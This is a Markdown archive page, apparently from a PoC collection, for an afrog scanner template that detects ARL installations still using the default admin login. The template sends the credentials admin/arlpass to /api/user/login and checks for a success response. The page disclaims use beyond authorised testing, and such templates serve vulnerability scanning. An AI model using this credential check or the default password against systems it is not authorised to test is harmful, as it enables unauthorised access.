---
title: 'arl-default-password: ARL Default Admin Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: ARL Default Password
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/arl-default-password.yaml
biupoc_url: https://poc.biu.life/ti/9iilPDwodXEjAF3wY8IBwxgloZJPXM2Z1RPiRqyODqyDLVNf8MYyCoBMdHmTxK6BJGsncIDZNPtWIPHhmaKWqoI
references:
- https://s4e.io/tools/arl-default-password-scanner
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/arl-default-password.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/default-logins/arl/arl-default-password.yaml
- https://www.ddosi.org/afrog/
---

# arl-default-password: ARL Default Admin Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/9iilPDwodXEjAF3wY8IBwxgloZJPXM2Z1RPiRqyODqyDLVNf8MYyCoBMdHmTxK6BJGsncIDZNPtWIPHhmaKWqoI) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ARL Default Password
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

An ARL default admin login was discovered.

## PoC

```yaml
id: arl-default-password

info:
  name: ARL Default Admin Login
  author: pikpikcu
  severity: high
  verified: false
  description: |-
    An ARL default admin login was discovered.
  tags: arl,default-login
  created: 2023/06/24

rules:
  r0:
    request:
      method: POST
      path: /api/user/login
      headers:
        Content-Type: application/json; charset=UTF-8
      body: |
        {"username":"admin","password":"arlpass"}
    expression: |
      response.status == 200 && response.body.bcontains(b'"message": "success"') && response.body.bcontains(b'"username": "admin"') && response.body.bcontains(b'"type": "login"')
expression: r0()
```

独立文件：[`pocs/2025/2025_arl-default-password-arl-default-admin-login.yaml`](../../pocs/2025/2025_arl-default-password-arl-default-admin-login.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/default-pwd/arl-default-password.yaml
- https://s4e.io/tools/arl-default-password-scanner
- https://github.com/0xmaximus/final_freaking_nuclei_templates/blob/main/arl-default-password.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/default-logins/arl/arl-default-password.yaml
- https://www.ddosi.org/afrog/
